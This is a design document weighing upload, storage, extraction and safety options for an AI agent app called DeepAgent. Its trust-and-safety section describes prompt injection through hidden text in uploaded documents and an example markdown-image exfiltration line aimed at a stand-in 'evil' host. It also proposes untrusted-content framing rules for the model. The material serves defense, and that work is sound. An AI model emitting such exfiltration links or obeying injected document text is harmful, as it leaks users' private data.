# Design space: file uploads for DeepAgent

**Question:** How should DeepAgent accept, store, process, and expose user-uploaded files (md, txt, csv, html, pdf, docx, xlsx, pptx) so the agent can read them across multiple devices, scoped to each authenticated Stytch member and org?

**Date:** 2026-10-21 (branch `feat/postgres-store`)

**Recommended design in one sentence:** First close the three security holes that already exist. Then the phone or browser asks the API for an upload id, streams the file to the API in one raw `PUT`, and the API saves it to local disk behind `backend/storage.py`. The API extracts the text once, in a separate process with limits on time and size, and writes one `ready` record owned by the member, with the thread link (`thread_id`) left empty until the file is attached to a chat. The agent reads the text at `/uploads/<upload_id>/<name>.md`. That file is copied into the agent's virtual filesystem once per thread, and every chunk the agent reads comes back wrapped in an "untrusted content" envelope.

---

## TL;DR

- **Fix three verified bugs before uploads ship.** All three exist today, and uploads make each one worse. (1) The web-result envelope can be closed early: `json.dumps` leaves a literal `</untrusted_web_content>` intact (`agent/tools.py:114-122`). (2) Agent-written HTML is served with no Content Security Policy (`backend/main.py:449-452`), and the preview iframe allows scripts with no network block (`ArtifactBlock.tsx:124,163`). (3) Chat markdown loads remote images, which is a zero-click way to leak data (`hast-util-sanitize/lib/schema.js:43,145`).
- **Store bytes on local disk now, behind an interface shaped like object storage.** The whole system already assumes one disk shared by the API and the worker: artifacts, the checkpointer, and the skill registry all live there. Moving only uploads to S3 would buy nothing until everything else moves too.
- **Use "mint, then raw PUT" to get files in.** `POST /uploads` checks auth and quota and returns an id. `PUT /uploads/{id}` streams the bytes, and the handler declares no body parameter, so authentication runs before any bytes are read. The same three steps later become a presigned-URL upload without changing the UI.
- **Extract text once, at upload time, in a subprocess the API controls.** Text goes to a `.md` path, never a `.pdf`/`.pptx` path. Raw binaries never enter agent state, because deepagents sends those whole, with no paging and no envelope.
- **Uploads belong to a member, and `thread_id` starts empty.** A new chat has no thread until its first message (`main.py:770,783`), so the "per-member library" schema is needed from day one. The UI can still show files per thread.

---

## Context

DeepAgent is a React/Vite UI that talks to a FastAPI backend (`backend/main.py`). The backend starts a Temporal workflow with one activity per run (`temporal/workflows.py`). The worker runs a LangChain **deepagents** agent (`agent/core.py:60`, model `google_genai:gemini-3.6-flash`). Events stream back to the UI over SSE and are also written to `artifacts/.events/<run>.jsonl`.

**Storage today** is JSON files under `artifacts/`, reached through a seam in `backend/store.py`. The `Identity` NamedTuple (`store.py:84`) carries member_id/org_id; `None` means pre-auth. Postgres is planned but not built (`docs/plans/postgres-store.md`); object storage is a later slice of that plan (`postgres-store.md:84,241`). `backend/storage.py` exists but is **empty**, reserved for exactly this feature.

**Shared disk is already assumed.** The API and the worker share `ARTIFACT_BASE` (`main.py:65`, `activities.py:113-117,150-155`). `docs/ARCHITECTURE_SNAPSHOT.md:44` says "Worker writes, API reads: shared disk assumed". The skill registry is read across processes (`agent/skills.py:33-37`), and the checkpointer is a SQLite file under the same base.

**Auth.** Stytch B2B sits behind `AUTH_ENABLED` (`backend/auth.py`). `get_principal` (`auth.py:157`) resolves the member and org. Identity reaches the worker through `WorkflowInput.user_id/org_id` (`workflows.py:32-33`), and the worker never works it out again. Standing rules: an IDOR (accessing another user's object by guessing its id) returns 404, and checking that something exists is the same as checking that the caller owns it.

**Agent filesystem.** The filesystem the agent sees is **virtual**: a LangGraph state channel named `files`, managed by deepagents' `StateBackend`. Skills are seeded into it on every run (`agent/skills.py:245`, `temporal/activities.py:~238-279`), and the model reads them on demand with `read_file`. Thread memory comes from `AsyncSqliteSaver` (`activities.py:150-155`).

**Trust.** Web results are wrapped in `<untrusted_web_content>` (`agent/tools.py:99-123`). Standing rule C2: nothing from a turn that contained untrusted output is automatically promoted into durable memory.

**Other constraints.**
- Writes use tmp + fsync + `os.replace`, deletes are soft (`deleted_at`), and ids are opaque and minted by the server.
- `python-pptx` and `openpyxl` are installed. `python-multipart`, `pypdf`, `python-docx`, and `boto3` are not.
- The recursion limit is 30 steps per run, and each tool call costs about 2 steps.
- Temporal payloads are capped at about 2 MB, so file bytes can never ride in `WorkflowInput`.
- The developer works solo, wants the system to work across devices (phones) once hosted, and is learning.

---

## The decisions

### Axis 1: Where uploaded bytes live

| Rank | Option | Best use case | Why it ranked here (for this repo) |
|------|--------|---------------|------------------------------------|
| 1 | **(a) Local disk behind an object-store-shaped `storage.py`** | One host, or one volume shared by API and worker | The rest of the system already needs a shared disk. Costs $0 and adds no new service. A phone is just another client of the same hosted API. |
| 2 | (c) S3-compatible object store (S3, R2, Supabase Storage) | Several hosts, many devices, large files, zero-egress serving | The right end state, but only once artifacts, the checkpointer, and the registry also leave the disk. Before then it doubles the byte stores and the signing code and adds credentials on two processes. |
| 3 | (b) Postgres `bytea` / large objects | Small files when Postgres is the only dependency and everything is under RLS | Postgres isn't built yet. Bloats backups and the write-ahead log, and can't hand out signed URLs. **Promoted later for derived extracted text** (see Axis 6f). |
| 4 | (d) Gemini Files API | An optional per-run accelerator for one huge PDF | Files are deleted after 48 h, can't be downloaded back, and lock you to one provider. Bypasses `read_file` and the untrusted envelope. A thread resumed on day 3 hits a dead URI. |

**(a) Local disk.** Bytes go to `artifacts/uploads/<org>/<member>/<upload_id>/original`, with extracted text next to them. The interface is `put_stream / open / delete / sign`, using opaque keys, and it **never hands a filesystem path to a caller**. That way the S3 swap later only changes the inside of `storage.py`. Signed links can reuse `_artifact_sig/_sign_artifact/_resolve_artifact` with realpath containment (`main.py:271-307`). Costs: a temp-file name that can't collide (`mkstemp`), and a retry on Windows `PermissionError`. Counterfactual: it breaks when the worker moves to another machine, but the whole system breaks at that moment anyway (`ARCHITECTURE_SNAPSHOT.md:44`).

**(c) S3-compatible.** The client uploads straight to the bucket with a presigned URL, and the API verifies afterwards. R2 costs $0.015/GB-month, has 10 GB free, and charges no egress. Supabase Storage puts RLS on `storage.objects`, but service keys bypass it. Costs: `boto3`, credentials on both API and worker, bucket CORS, and lifecycle rules for orphans. A local dev backend is also needed: the MinIO community repo went into maintenance in Dec 2025 and was archived in 2026, so use Garage, SeaweedFS, LocalStack, or simply (a). **Verified correction:** R2 presigned URLs support only GET/HEAD/PUT/DELETE. R2 has **no presigned POST**, so it can't enforce a `content-length-range` size cap at signing time. On R2 you must `HeadObject` after upload and delete oversized objects.

**(b) Postgres bytea.** A single value is limited to 1 GB. Large objects can reach 4 TB but aren't covered by row RLS and need `vacuumlo` cleanup. Every download goes through the API. Blocked today because the Postgres slice isn't built, and the JSON fallback would need (a) anyway.

**(d) Gemini Files API.** 2 GB per file, 20 GB per project, gone after 48 h. Deleting on our side can't reach Google's copy, so it must be excluded anywhere erasure is promised.

**The argument.** The axis report ranked S3 first, with disk as a dev fallback. The challenge showed the multi-host benefit is illusory: uploads alone on S3 don't let the API and worker split, because artifacts (`activities.py:113-117`, `main.py:425-468`), the checkpointer (`activities.py:150-155`), and the skill registry (`skills.py:33-37`) still need the shared disk. It also caught a contradiction ("presigned POST with a size range" plus "prefer R2"). **Ruled for the challenge**: disk is #1 now, and S3 is #2 with an explicit trigger (see "When to revisit"). The challenge also flagged a third byte store everyone missed, the LangGraph checkpoint. That is handled under Axes 4 and 5.

---

### Axis 2: How bytes arrive

| Rank | Option | Best use case | Why it ranked here (for this repo) |
|------|--------|---------------|------------------------------------|
| 1 | **(e') Mint, then raw streaming PUT** (`POST /uploads` → `PUT /uploads/{id}`) | Browser and phone clients uploading one file at a time through your own API | Auth runs before any bytes are read. Errors (401/429) are readable at the mint step, before the upload. Retries don't create duplicates. No new dependency. Same three-step shape as presigned uploads later. |
| 2 | (a) Multipart `POST` via FastAPI, written auth-first | Several files plus form fields in one request; non-JS clients; UTF-8 filenames without encoding | Nearly tied. Needs `python-multipart` and a byte-counting wrapper, because Starlette doesn't cap file parts. The naive `file: UploadFile` version is a denial-of-service (DoS) hole. |
| 3 | (b) Presigned PUT/POST straight to object storage, then a "complete" call | Hosted, many devices, medium-to-large files; the API carries no upload bandwidth | The end state. Today there is nothing to sign against: no bucket, no boto3, an empty `storage.py`. |
| 4 | (c) Resumable uploads (tus, S3 multipart) | Hundreds of MB over flaky mobile networks | Solves the wrong problem: target documents are usually under 25 MB. Most moving parts, and `tusd` is another service to run. |
| 5 | (d) Base64 inside JSON | Tiny attachments in a remote call (RPC) | Adds 33% to the size. The whole body is read into memory before auth, so it is a pre-auth memory DoS. Tempts adding file bytes to `StartRunBody` → `WorkflowInput`, which fails at about 1.5 MB+ with TMPRL1103. |

**(e') Mint + raw PUT.**
1. The client calls `POST /uploads` with a small JSON body `{filename, size, content_type}`. The server checks auth, the per-org quota, and the declared size, then returns an id.
2. The client streams `fetch(url, {method: "PUT", body: file})`. The handler takes only `request` plus `Depends(get_principal)` and **declares no body parameter**. FastAPI reads the body only `if body_field:` (`fastapi/routing.py:425-488`), so auth runs first. The handler then does `async for chunk in request.stream()`, returns 413 once the byte count passes the cap, and writes through `storage.py`.

Costs: about 40 lines. One file per request, so phones need a concurrency limit. A progress bar needs `XMLHttpRequest`, not `fetch`, which is equally true of (a) and (b). Shipped by Dropbox `/files/upload`, Google Drive `uploadType=media`, and GitHub release assets. **Judge note:** because the filename travels in the mint JSON, the challenge's "non-Latin-1 filename in a header" problem disappears.

**(a) Multipart.** This is FastAPI's standard way to accept file uploads. Pitfalls verified in the installed source:
- FastAPI reads the whole form before running dependencies.
- Starlette's 1 MB `max_part_size` applies only to non-file fields (`starlette/formparsers.py:181-187`). File parts spill to disk with no limit (line 230).
- Uvicorn has no setting for maximum body size.

The safe form takes `request: Request`, authenticates, then calls `request.form(max_files=...)` itself while counting bytes.

**(b) Presigned.** The API mints the id and signs a key like `org/<org>/member/<m>/<id>`. The client uploads directly, then `POST /uploads/{id}/complete` runs `HeadObject` (size and type check), sniffs the content, and marks the upload ready. The signature is the only auth on the upload itself, so "complete" must re-check ownership and return 404 on failure. Shipped by AWS, Supabase signed upload URLs, Uppy AwsS3, UploadThing, and Vercel Blob.

**(c) Resumable.** The client sends `POST` with `Upload-Length`, then `PATCH` requests with `Upload-Offset`, then `HEAD` to resume. S3 multipart parts are 5 MiB to 5 GiB, with at most 10,000 parts.

**(d) Base64.** Gemini `inline_data` and Anthropic base64 document blocks both work this way, and both cap the inline size.

**The argument.** The challenge accepted "auth before bytes" but sharpened it with four points.
1. It saves server memory and disk, **not bandwidth**. Browsers never send `Expect: 100-continue`, so the phone keeps uploading. Uvicorn then closes the connection on an unread body (`h11_impl.py:521-523`), and the browser shows "Failed to fetch" instead of a readable 401. An expired Stytch token on a phone waking from the background then looks like a network error. **This is why the mint step is #1 rather than a bare PUT**: the mint returns a readable 401 or 429 before any large body is sent.
2. Adding any later dependency that takes a Pydantic body silently brings back "read everything before auth" (`fastapi/dependencies/utils.py:147-154`). This needs a regression test: send 10 MB with no bearer token and assert a fast 401.
3. A PUT that mints its own id isn't idempotent (repeating it creates a second file), which is a second reason for the mint step.
4. Once hosted, a reverse proxy may buffer the whole body before FastAPI sees it. Defaults recalled from memory: nginx `proxy_request_buffering on`, `client_max_body_size 1m`. Configure the proxy.

**Ruled:** (e') first, (a) a close second.

---

### Axis 3: Where text extraction runs

| Rank | Option | Best use case | Why it ranked here (for this repo) |
|------|--------|---------------|------------------------------------|
| 1 | **(a') In the API, synchronously, in a one-worker subprocess pool with caps** | A single host where API and worker share a disk; documents under ~25 MB | Isolates segfaults, memory blowups, and GIL contention (the global interpreter lock: one Python process runs one thread's Python code at a time). Needs no Temporal plumbing. The upload returns an already-`ready` id, so no run can start before parsing finishes. The API already owns the JSON registry. |
| 2 | (b) A dedicated Temporal activity/workflow on upload | API and worker on different hosts; parsing that needs an LLM summary or OCR; Postgres for status | Worth it once hosted and split. Today the worker can't safely flip status in a registry only the API writes, and Temporal retries don't help a deterministic parse. |
| 3 | (a) In the API with plain `asyncio.to_thread` | Text formats only (md/txt/csv/html) | Fine for formats that need no native parser. For PDF/OOXML, a parser crash or bomb hits the process holding the Stytch secrets and the HMAC key. |
| 4 | (f) Hybrid: extracted text plus the raw PDF kept for visuals | Scanned or chart-heavy PDFs | An add-on, not a location. Comes later as an explicit `view_pages(id, range)` tool (see Axis 4). |
| 5 | (c) Lazily, at run start (seed time) | A prototype, or md/txt/csv only | Parsing delays the first token and repeats every run. A zip bomb burns all 3 activity retries inside the process serving up to 10 runs. |
| 6 | (d) A separate sandboxed parsing service (Tika, docling-serve, unstructured-api, Gotenberg) | Hostile multi-tenant uploads, OCR, heavy ML layout | Best isolation, but the highest operational load for one developer. The right end state if signups become public. |
| 7 | (e) No parsing; raw file sent to Gemini | Scanned PDFs where layout is the content | Only PDF gets real document understanding. The file is sent whole on every read, with no paging, no grep, and no envelope (verified, `backends/state.py:198-201`). Fails a safety invariant, so it ranks last. |

**(a') Subprocess in the API.** A `ProcessPoolExecutor(max_workers=1)` runs a pure function `parse_file(bytes, kind) -> text`. On timeout, the pool is killed and rebuilt. On Linux, `RLIMIT_AS` (a cap on the process's address space) can be set in the initializer. Windows has no `setrlimit`, so memory there is bounded by the pre-parse checks below.
- **Libraries:** `pypdf>=6.10.2` (BSD-3; four DoS fixes up to 6.10.2, so keep page caps), `python-docx` (use `Document.iter_inner_content()` so tables stay in body order), `openpyxl` with `load_workbook(read_only=True, data_only=True)` (defusedxml is used automatically), `python-pptx` (verified safe against XXE, an attack that abuses XML entity references: `resolve_entities=False`), BeautifulSoup plus `markdownify` for HTML, and stdlib `csv` plus `charset-normalizer` for text.
- **Avoid:** PyMuPDF (AGPL, with obligations triggered by network use once hosted), `html2text` (GPL), and `markitdown`. markitdown is MIT, but you lose control over caps (pandas reads whole sheets), it has a pdfminer pickle-CMap CVE history, and its `convert()` fetches URLs.
- **Unverified alternative:** `pypdfium2`, which may be faster and releases the GIL.
- **Checks before any parser runs:** open the file with `zipfile` and reject total uncompressed size over ~100 MB, any member with a compression ratio over ~100:1, or more than ~1000 members. Also cap the file at 25 MB and cap PDF page count.

**(b) Temporal activity.** The handler stores the bytes, then calls `start_workflow(ParseWorkflow, {file_id, user_id, org_id})`. It needs an `activity_executor`, because `worker.py` registers only `run_deep_agent` and has none. It also needs its own task queue (`max_concurrent_activities=10` is shared with agent runs), a status-polling UI, `maximum_attempts` set to 1-2, and a rule for runs started before parsing finishes.

**(a) to_thread.** Lowest complexity. `pypdf` is pure Python and holds the GIL, so a big PDF slows SSE for everyone.

**(c) Lazy at seed time.** About 15 lines next to `seed_files`.

**(d) Sandboxed service.** A container with no network, a read-only filesystem, and CPU/memory limits. `parse_file` becomes an HTTP call.

**(e) Raw to Gemini.** About 258 tokens per page, up to 1000 pages or 50 MB. DOCX/PPTX/XLSX get no native understanding.

**The argument.** The axis report ranked (b) first. The challenge argued that the property that matters is **isolation, not Temporal**:
- (b) gets isolation only by adding a process pool, which the API can use directly.
- (b)'s durable retries are useless for a deterministic parse.
- The Axis 6 challenge showed the worker can't safely write the API-owned JSON registry.

Crash-during-parse is covered by blob-first ordering plus a startup sweep (like `_recover_running_runs`, `main.py:891`). **Ruled for the challenge.** One condition: `parse_file` stays a pure function, so moving it into an activity later is a one-file change.

---

### Axis 4: How the model reads uploaded content

| Rank | Option | Best use case | Why it ranked here (for this repo) |
|------|--------|---------------|------------------------------------|
| 1 | **(e) Hybrid: a manifest in the prompt, extracted text seeded once per thread at `/uploads/<id>/<name>.md`, write/edit denied, envelope on every tool result; native PDF later via an explicit tool** | 1-20 files per thread, under ~150k tokens total | Reuses the skills seeding path and keeps built-in `read_file` paging and `grep`. Measured checkpoint cost is small. Every page is wrapped. |
| 2 | (b') Read-only `CompositeBackend` route for `/uploads/`, backed by `storage.py` | A per-member library with many files; several hosts; deletes that must stop reads instantly | The cleanest delete story, read-only by construction. Costs a custom backend that implements `ls/read/grep/glob` (~80 lines), plus a contract test against deepagents upgrades. The upgrade path. |
| 3 | (b) Plain seeding of extracted text, done the way skills are today (re-seeded every run, envelope baked into the file) | The quickest prototype | Re-seeding every run adds a delta per run. An envelope at the top of the file is missing from page 2 onward. The agent can overwrite the user's document. |
| 4 | (d) Native multimodal PDF (base64 file block or Files API URI) | Scanned PDFs, charts, layout | Only as an explicit `view_pages(id, range)` tool. Through `read_file` it is sent whole, with no envelope and no 20k-token cap, and stays in history. |
| 5 | Custom `read_upload(id, offset, limit)` tool | When the model must never see paths | Rebuilds pagination and loses `grep`/`glob`, for no security gain over (e) (the adversary conceded this). |
| 6 | (a) Full text inlined in the user message | One small file in one turn | Hits two current bugs: `label=input.user_message` is echoed into SSE and the event log (`activities.py:141`), and Temporal payload limits. Worst for injection, because the text arrives in the user role. deepagents moves it to the filesystem above 50k tokens anyway. |
| 7 | (f) Sandboxed code over the file (pandas) | Exact aggregates over 100k-row sheets | Blocked: execution is off, and `StateBackend` execute raises a hard error (`skills.py:17-20`). |
| 8 | (c) Chunking + embeddings + a `search_uploads` tool (RAG) | Corpora over ~1M tokens; a cross-thread org library | Premature. Needs Postgres plus pgvector, and is weak at whole-document summaries. |

**(e) Hybrid.**
- **Manifest.** An `UploadsMiddleware`, modelled on `SkillsMiddleware` (`core.py:79`), adds about 50 tokens per file to the prompt: name, type, page or row count, and path.
- **Seeding.** Extracted text is seeded at `/uploads/<upload_id>/<safe-name>.md` only when it is **newly attached** to the thread. A deleted or detached file gets `{path: None}` written at the next run start, which deletes it from the virtual filesystem.
- **Read-only.** `create_deep_agent(permissions=[FilesystemPermission(operations=[write, edit], paths=["/uploads/**"], mode="deny")])` (`graph.py:277`) stops the agent overwriting the user's copy.
- **Envelope.** A ~20-line `AgentMiddleware.wrap_tool_call` (`langchain/agents/middleware/types.py:674`, verified) wraps every `read_file` or `grep` result that touches `/uploads/` (see Axis 7).

Budget: `read_file` defaults to 100 lines and caps each result at about 80k characters (`filesystem.py:891,1626`). Under recursion 30, that allows about 8 reads per run.

**(b') Route.** `CompositeBackend(default=StateBackend, routes={"/uploads/": UploadsBackend})` (`backends/composite.py:180-204`). Write/edit/delete raise `NotImplementedError` by default (`protocol.py:629-718`). The worry that the route would let paths escape their directory (path traversal) was refuted: `validate_path` runs on every tool call (`filesystem.py:1757,1963`), and an id-keyed backend never joins a client path onto disk.

**(b) Plain seeding.** The skills code path is `activities.py:271-273`.

**(d) Native PDF.** `.pdf/.ppt/.pptx` map to the "file" type (`backends/utils.py:57-59`) and are returned whole (`state.py:198-201`). Google profiles have no `pdf_tool_message` field, so the gate doesn't block them. Gemini really does receive the bytes.

**The argument.** Two verified corrections shaped this ruling.
1. **Checkpoint bloat was overstated by everyone.** `files` and `messages` are both `DeltaChannel(snapshot_frequency=50)`. A delta channel stores only changes; it writes a full snapshot after **50 writes to that channel**, not every super-step (verified: `deepagents/graph.py:70-73` for messages, `filesystem.py:1069` for files, `langgraph/pregel/_checkpoint.py:50-70`). In the live `.checkpoints.sqlite`, writes to `messages` total **2.78 MB** and writes to `files` total **0.29 MB**. Reading a document costs about 10× what seeding it costs. So bloat is not a reason to rank against seeding.
2. **Neither seeding nor a route erases content the agent has already read**, because read results live in `messages`. The real differences are the envelope (wrap each page, either way) and topology (several hosts or a big library).

The pragmatist and scout rebuttals switched to the route. The adversary and operator rebuttals switched to seeding. **Ruled for seeding (e) on evidence:**
- It reuses built-in `grep` and paging.
- Write-deny is a documented parameter.
- The envelope middleware is needed in both designs.
- The route's advantages appear only under conditions this repo doesn't have yet.

---

### Axis 5: Scope and lifetime

| Rank | Option | Best use case | Why it ranked here (for this repo) |
|------|--------|---------------|------------------------------------|
| 1 | **(b) Member-owned upload with `thread_id` nullable from day one, plus an attachments join table** | Attaching in a new chat; reusing a CV or dataset across chats; uploading from a phone share sheet before any chat exists | Required by the code: `thread_id` is minted only on the first message (`main.py:770`, "Thread materializes on this first message", `main.py:783`). Mirrors the user-skill tier (`_owned`, `store.py:97`). |
| 2 | (a) Per-thread attachments | "Summarize this PDF" inside one chat | The right **default UI view** on top of (b). As a schema it can't represent a file attached before its thread exists. |
| 3 | (f) Project/workspace scope (a set of threads that share files) | What ChatGPT Projects and Claude Projects ship | A natural step after (b), but it needs a new entity. |
| 4 | (e) "Don't keep in history" (ephemeral) mode | Payslips, medical letters | Honest promise: "not reused in later turns", not "not stored". True ephemerality needs a threadless run, which the API never produces (`main.py:770` always mints a uuid), and content still survives in events and Temporal history. |
| 5 | (g) Stub old reads: after each turn, replace earlier upload-read contents in the checkpoint with `{upload_id, sha256}` | Heavy library reuse where real erasure matters | Makes deleting a file stop being a mass wipe of every conversation that read it. But it rewrites checkpointed messages (no deepagents API exists for this) and costs re-reads under recursion 30. Untested. |
| 6 | (c) Org-shared library | Team handbook, specs | The highest leak and injection reach. Wait for RLS (`HISTORY.md:321`), an admin publish gate (`reverify_network` + `require_role`, `auth.py:185,239`), and a cross-tenant leak test. |
| 7 | (d) Promotion into M2/M3 memory | "Remember my style guide" | Blocked by C2 (uploads are untrusted). M2 is unbuilt and M3 waits on Platform 3 (`HISTORY.md:26-29,318-330`). Only an explicit, provenance-tagged "remember this". |

**(b)** Row: `{upload_id, user_id, org_id, thread_id NULL, filename, sniffed_mime, size, sha256, page_count, extracted_chars, status, created_at, deleted_at}`, plus `attachments(thread_id, upload_id, attached_at, detached_at)`. `StartRunBody.upload_ids` is checked in `_start_agent_run`, and an unowned id returns **404**, not a silent drop. The attachment is bound to the thread the run uses. A person in two orgs gets two libraries, because a Stytch `member_id` is per (person, org) (`AUTH.md:61,154`). Shipped by ChatGPT Library (survives chat deletion) and private Claude Projects.

**(a)** One table mirroring the thread record; tenancy comes free via `owns_thread` (`store.py:305`). ChatGPT chat uploads work this way (deleted 30 days after the chat is deleted).

**(f)** ChatGPT and Claude shared projects.

**(e)** ChatGPT Enterprise transient files (48 h). Notion's API deletes unattached uploads after 1 h.

**(c)** Glean enforces source permissions at query time. A poisoned PDF here would reach every member.

**(d)** Needs a memory namespace that traces each fact back to its source file.

**The argument.** The axis report ranked per-thread (a) first ("cheaper; upgrade later"). The challenge showed the default flow, attaching a PDF in a new chat, already needs an unattached row: (b)'s schema. **Ruled for the challenge.**

The challenge also proved the erasure story is incomplete. The claim "events hold file names only" is false today:
- `run_start` publishes the user message (`activities.py:141`).
- Model tokens can quote the file.
- `final_response` goes into Temporal history (`activities.py:475`).
- `DELETE /threads` keeps runs, events, and artifacts (`main.py:533-535`).
- Nothing calls `adelete_thread` (`langgraph/checkpoint/sqlite/aio.py:602`).

So the honest v1 promise is **"delete stops all future reads."** Real erasure is a separate project: a run-scoped purge of the checkpoint, event logs, artifacts, and registry.

---

### Axis 6: Integrity and atomicity (these are layers, not alternatives)

The challenge correctly pointed out that these "options" are **layers**: a visibility rule, a write mechanism, a recovery sweep, a naming scheme, and a place for derived data. You pick one per layer, and they stack. The rank shows build priority.

| Rank | Option (layer) | Best use case | Why it ranked here (for this repo) |
|------|----------------|---------------|------------------------------------|
| 1 | **(b) Visibility invariant: a `ready` row always points at complete, verified bytes** (layer: rule) — **blob-first** while bytes stream through the API; **row-first (pending → ready)** once presigned | Always | The rule every reader and the seed step rely on. Ordering depends on who writes the bytes (see below). |
| 2 | **(a) `mkstemp` in the destination dir + fsync + `os.replace`, write-once per-id paths, retry on `PermissionError`** (layer: mechanism) | One host; Windows dev | Matches the repo's existing pattern, fixed for uploads. Write-once paths avoid Windows' "replace a file that's open" failure. |
| 3 | **(e) Orphan/GC sweeps: startup sweep of stray `*.tmp` files plus a diff of the directory against the registry, dry-run first** (layer: recovery) | Mandatory with (a)/(b) | This is what makes blob-first safe. Precedent: `.corrupt` handling (`main.py:185-207`) and `_recover_running_runs`. |
| 4 | (d) Object-store PUT with `x-amz-checksum-sha256` and `If-None-Match: *` (layer: mechanism, hosted) | S3 when hosted | S3 rejects corrupt transfers (`BadDigest`) and supports create-once writes (412). Needs boto3. Covers the transfer, not the metadata. |
| 5 | (f) Extracted text in Postgres `bytea`, in the same transaction as metadata (layer: derived store) | Small derived text once Postgres lands | Truly atomic, with no orphans. Blocked until Postgres exists. |
| 6 | (c) Content-addressed storage *layout* (key = sha256) (layer: naming) — **keep sha256 as a column, defer the layout** | Dedup at scale (git, OCI registries) | Dedup across tenants leaks whether a file exists, so it must be scoped per org, which makes the savings tiny. Shared blobs need refcounting, which conflicts with per-upload hard delete. |

**Blob-first (v1, bytes through the API):**
1. Stream to `uploads/.tmp/<id>`, hashing sha256 as you go.
2. Run the zip and magic-byte checks, then fsync.
3. `os.replace` to the write-once path `<org>/<member>/<id>/original`.
4. Extract to `extracted.md` the same way.
5. Write **one** registry row, already `ready`, or `failed` with an error.

A crash can leave only two things behind: a stray temp file or a directory with no row. Both are swept, and the directory path holds org/member/id, so the owner is known. A row never exists before its bytes do, so a "forgot to filter `status='ready'`" bug can't happen. It also costs one JSON rewrite instead of two. Every registry change rewrites and fsyncs the whole file and blocks the event loop.

**Row-first (hosted, presigned):** you must record intent before signing a URL for bytes the server never sees. That gives `pending → verify (HeadObject size + sha256) → ready`, and the GC sweep becomes mandatory.

**Mechanism notes.** Linux needs an fsync on the parent directory for a durable rename; Windows can't open directories. Windows `os.replace` raises `PermissionError` (WinError 5) if antivirus or an open handle holds the target.

**Existing debt.** Several writers use a fixed temp name: `main.py:158`, `store.py:129,413`, `claim_legacy.py:39`.

**The argument.** The axis report argued concurrent uploads would race on the fixed temp name. The challenge disproved it: `_save_registry` is synchronous, with no `await`, in one uvicorn process (`main.py:1058`; `start.bat` has no `--workers`). A race would need `to_thread`, multiple workers, or `claim_legacy.py` running alongside the API. **Ruled for the challenge**: the fixed temp name is debt to fix, not the reason for the design. Blob-first is right for v1, row-first for hosting.

**Judge synthesis (reconciling Axes 2 and 6).** The mint step doesn't need a persisted pending row. The mint can return an HMAC-signed ticket over `(upload_id, member, org, declared_size, expiry)` using the existing `_artifact_sig` pattern, with the quota held as an in-memory reservation. This is safe in a single process. Blob-first survives intact. A retried PUT with the same id returns the existing row.

---

### Axis 7: Trust and safety (these are layers, not alternatives)

These are layers of defense in depth; ranks 1-4 all ship. The rank says what matters most if time runs short, judged by whether the layer works **without relying on the model resisting injection**.

| Rank | Option (layer) | Best use case | Why it ranked here (for this repo) |
|------|----------------|---------------|------------------------------------|
| 1 | **(f) Close outbound (exfiltration) channels: no remote images in chat markdown; CSP `sandbox allow-scripts; default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data:; connect-src 'none'` on agent HTML; confirm or limit `web_search` in runs that read an upload** | Any agent that reads untrusted content and holds private data | Fixes bugs that exist today, protects web results too, and works even after the model has been fooled. One file in `TextBlock.tsx`, one header in `main.py`. |
| 2 | **(e) File-level checks: 25 MB cap counted while streaming, magic-byte allowlist (`%PDF-`, `PK\x03\x04` plus `[Content_Types].xml`, otherwise valid UTF-8), zip size/ratio/member caps, PDF page cap, defusedxml / `resolve_entities=False`; originals served as `attachment` with `nosniff` and a CSP sandbox** | Every upload system | Defends availability and the parsers, not data. Never trust the client's Content-Type or filename. |
| 3 | **(c) Sanitize extracted text: NFKC normalization; strip zero-width, bidi, and Unicode Tag characters (U+E0000-E007F); drop HTML script/style/hidden nodes; flag hidden runs (`w:vanish`) and white or tiny text; label notes and comments; report "N hidden spans removed"** | Documents from others (AgentFlayer-style hidden text) | About 30 lines in the extractor. More important for uploads than for web results, because uploads miss the accidental `ensure_ascii` escaping that web results get. Some false positives (ZWJ in emoji). |
| 4 | **(b) Untrusted framing + taint: a per-upload random tag (e.g. `<untrusted_upload_k3f9>`) applied to *every* tool result, a system rule that `/uploads/` is untrusted, closing tags neutralized; `saw_untrusted` carried in the activity result** | Lowering injection odds; the C2 gate | Probabilistic (OWASP LLM01: delimiting alone isn't enough). **Don't reuse `_wrap_untrusted` as written**: its closing tag can be escaped, and JSON-encoding a whole document makes it one line, which breaks paging and grep. |
| 5 | (d) Human review gate (like org skills, `store.py:494-516`) | Org-shared files; M3 promotion | Heavy friction when the uploader is the reader, and humans miss white text. |
| 6 | (g) Injection classifier (Azure Prompt Shields, Prompt Guard, Lakera) | A warning badge | Never the gate. Sends user documents to a third party, a privacy cost. |
| 7 | ClamAV | Files that will be executed or redistributed | Documents here are parsed, never executed. Needs ~1 GB of RAM and an update daemon. Deferred. |
| 8 | (a) Treat uploads as trusted plain context | Never | Completes the "lethal trifecta" (private data + untrusted content + an outbound channel). Breaks C2. Rejected. |

**The three existing bugs (all verified by the challenge):**
1. `json.dumps` in `_wrap_untrusted` leaves `</untrusted_web_content>` intact (`agent/tools.py:114-122`), so a web page can close its envelope.
2. Agent HTML is a bare `HTMLResponse` with no CSP and no `nosniff` (`main.py:449-452`). Worse, the preview iframe's `sandbox="allow-scripts"` (`ArtifactBlock.tsx:124,163`) doesn't block network calls. An injected agent can call `generate_html` (`tools.py:230`) and exfiltrate the moment the preview renders, with zero clicks. Also, cookies aren't separated by port, so JS-readable Stytch cookies are exposed on the same hostname (`AUTH.md`, "Known limits").
3. `hast-util-sanitize` 5.0.2's default schema allows `http/https` image URLs (`lib/schema.js:43,145`), and `react-markdown` 9.1.0 has no `urlTransform`. So `![](https://evil/?d=SECRET)` loads automatically, the EchoLeak pattern (CVE-2025-32711).

**Real-world cases:** AgentFlayer (Zenity, Black Hat 2025: white size-1 text in a Drive document); EchoLeak (M365 Copilot); Greshake et al. 2023; hidden reviewer prompts in arXiv papers; ASCII smuggling with Tag characters.

**The argument.** The axis report ranked file checks (e) first and framing (b) second. The challenge argued that framing only lowers the odds while two zero-click leak channels are open today, and that uploads add a large, persistent third leg to the trifecta. **Ruled for the challenge**: (f) first. Framing drops to fourth, but it still ships, rebuilt so it wraps every page.

---

## How the choices connect

**Dependencies (A requires B, C conflicts with D):**
- **Axis 2 (e') mint + PUT requires Axis 1 (a) shared disk.** Bytes land on the API's disk, and the worker must see them. When hosts split, both flip together: (a)→(c) and (e')→(b). The three steps (mint, upload, finish) stay the same, so the UI doesn't change.
